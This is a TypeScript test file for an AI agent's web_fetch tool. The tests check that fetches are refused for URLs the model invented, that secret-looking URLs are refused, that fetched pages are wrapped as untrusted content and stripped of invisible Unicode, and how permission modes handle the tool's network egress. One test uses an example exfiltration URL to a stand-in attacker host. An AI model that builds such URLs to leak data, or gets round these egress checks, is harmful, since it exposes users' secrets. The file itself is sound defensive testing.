// Auto-tests: the assembled web_fetch tool (origin gate + tiered secret-scan + budget + fetch + link-preserve +
// sanitize + untrusted wrap). Transport/resolver/clock injected — no network.

import { test } from "node:test";
import assert from "node:assert/strict";
import { createWebFetchTool } from "../src/web/webTools.ts";
import { WebOrigins } from "../src/web/origins.ts";
import type { RawResponse } from "../src/web/httpFetch.ts";
import { createDefaultPermissions, type PermissionRule } from "../src/permissions/permissions.ts";

const CTX = { cwd: "." };
const PUBLIC = async () => ["93.184.216.34"];
const html = (body: string): RawResponse => ({ status: 200, headers: { "content-type": "text/html" }, body, truncated: false });
const SECRETY = "A".repeat(70); // matches the base64 blob pattern (a placeholder, not a real credential)

function tool(origins: WebOrigins, request: (u: URL) => Promise<RawResponse>, extra = {}) {
  return createWebFetchTool({ origins, resolve: PUBLIC, request: async (u) => request(u), now: () => "2026-07-13", ...extra });
}

test("web_fetch: REFUSES a URL the model invented (not in the origin set) — the exfil master control", async () => {
  const p = new WebOrigins(); p.startTurn();
  const t = tool(p, async () => html("<p>x</p>"));
  const out = await t.execute({ url: "https://attacker.com/?data=secret" }, CTX);
  assert.match(out, /Refused/);
  assert.match(out, /constructed by the model/);
});

test("web_fetch: fetches a SEEN url, returns untrusted-wrapped text, and page links become fetchable (tier-3)", async () => {
  const p = new WebOrigins(); p.startTurn();
  p.add("https://example.com/a", "user");
  const t = tool(p, async () => html('<p>hi there <a href="/next">next</a></p>'));
  const out = await t.execute({ url: "https://example.com/a" }, CTX);
  assert.match(out, /UNTRUSTED WEB CONTENT/);
  assert.match(out, /hi there/);
  assert.match(out, /next \(https:\/\/example\.com\/next\)/);
  assert.match(out, /retrieved 2026-07-13/);
  assert.equal(p.originOf("https://example.com/next").seen, true, "an extracted page link enters the origin set");
});

test("web_fetch: invisible-Unicode is stripped from the returned text", async () => {
  const p = new WebOrigins(); p.startTurn();
  p.add("https://example.com/a", "user");
  const zw = String.fromCodePoint(0x200b);
  const t = tool(p, async () => html(`<p>he${zw}llo</p>`));
  const out = await t.execute({ url: "https://example.com/a" }, CTX);
  assert.match(out, /hello/);
  assert.ok(!out.includes(zw), "zero-width char removed");
});

test("web_fetch: secret-looking URL refused when search-tier, allowed-with-note when user-typed", async () => {
  const secret = `https://host.com/c?data=${SECRETY}`;
  const p1 = new WebOrigins(); p1.startTurn(); p1.add(secret, "search");
  const refused = await tool(p1, async () => html("<p>x</p>")).execute({ url: secret }, CTX);
  assert.match(refused, /Refused/);
  assert.match(refused, /secret-looking/);

  const p2 = new WebOrigins(); p2.startTurn(); p2.add(secret, "user");
  const allowed = await tool(p2, async () => html("<p>x</p>")).execute({ url: secret }, CTX);
  assert.match(allowed, /note:/);
  assert.match(allowed, /UNTRUSTED WEB CONTENT/);
});

test("web_fetch: the fetch budget refuses beyond the per-turn cap", async () => {
  const p = new WebOrigins({ maxFetchesPerTurn: 1 }); p.startTurn();
  p.add("https://a.com/1", "user"); p.add("https://a.com/2", "user");
  const t = tool(p, async () => html("<p>x</p>"));
  assert.match(await t.execute({ url: "https://a.com/1" }, CTX), /UNTRUSTED WEB CONTENT/);
  assert.match(await t.execute({ url: "https://a.com/2" }, CTX), /Refused/);
});

test("web_fetch: a cross-host redirect is bounced (not followed) and its target becomes fetchable", async () => {
  const p = new WebOrigins(); p.startTurn(); p.add("https://example.com/go", "user");
  const t = tool(p, async () => ({ status: 302, headers: { location: "https://other.com/landing", "content-type": "text/html" }, body: "", truncated: false }));
  const out = await t.execute({ url: "https://example.com/go" }, CTX);
  assert.match(out, /Redirected off-site/);
  assert.equal(p.originOf("https://other.com/landing").seen, true);
});

test("web_fetch: a benign git-SHA URL from SEARCH tier is FETCHED (carve-out), not refused", async () => {
  const url = `https://raw.githubusercontent.com/o/r/${"a".repeat(64)}/file.ts`;
  const p = new WebOrigins(); p.startTurn(); p.add(url, "search");
  const out = await tool(p, async () => html("<p>code</p>")).execute({ url }, CTX);
  assert.match(out, /UNTRUSTED WEB CONTENT/);
  assert.doesNotMatch(out, /Refused/);
});

test("web_fetch: an ENTITY-encoded zero-width char is stripped (decode happens BEFORE sanitize)", async () => {
  const p = new WebOrigins(); p.startTurn(); p.add("https://example.com/a", "user");
  const out = await tool(p, async () => html("<p>he&#x200b;llo</p>")).execute({ url: "https://example.com/a" }, CTX);
  assert.match(out, /hello/);
  assert.ok(!out.includes(String.fromCodePoint(0x200b)), "the decoded zero-width char is then sanitized out");
});

test("permissions: with --web, web_fetch ASKS even in acceptEdits (network egress ≠ file edit); bypass still allows", () => {
  const webAsk: PermissionRule[] = [{ tool: "web_fetch", decision: "ask", reason: "egress" }];
  const req = { toolName: "web_fetch", args: { url: "https://x.com/" }, readOnly: false };
  assert.equal(createDefaultPermissions("acceptEdits", webAsk).decide(req).decision, "ask");
  assert.equal(createDefaultPermissions("default", webAsk).decide(req).decision, "ask");
  assert.equal(createDefaultPermissions("bypass", webAsk).decide(req).decision, "allow", "bypass is an explicit allow-all opt-in");
  assert.equal(createDefaultPermissions("plan", webAsk).decide(req).decision, "deny", "plan is read-only — no network egress (deny beats the seeded ask rule)");
  // Prove the seeded rule is WHAT flips the defect: without it, acceptEdits auto-allows web_fetch (no ask, no URL shown).
  assert.equal(createDefaultPermissions("acceptEdits", []).decide(req).decision, "allow");
});
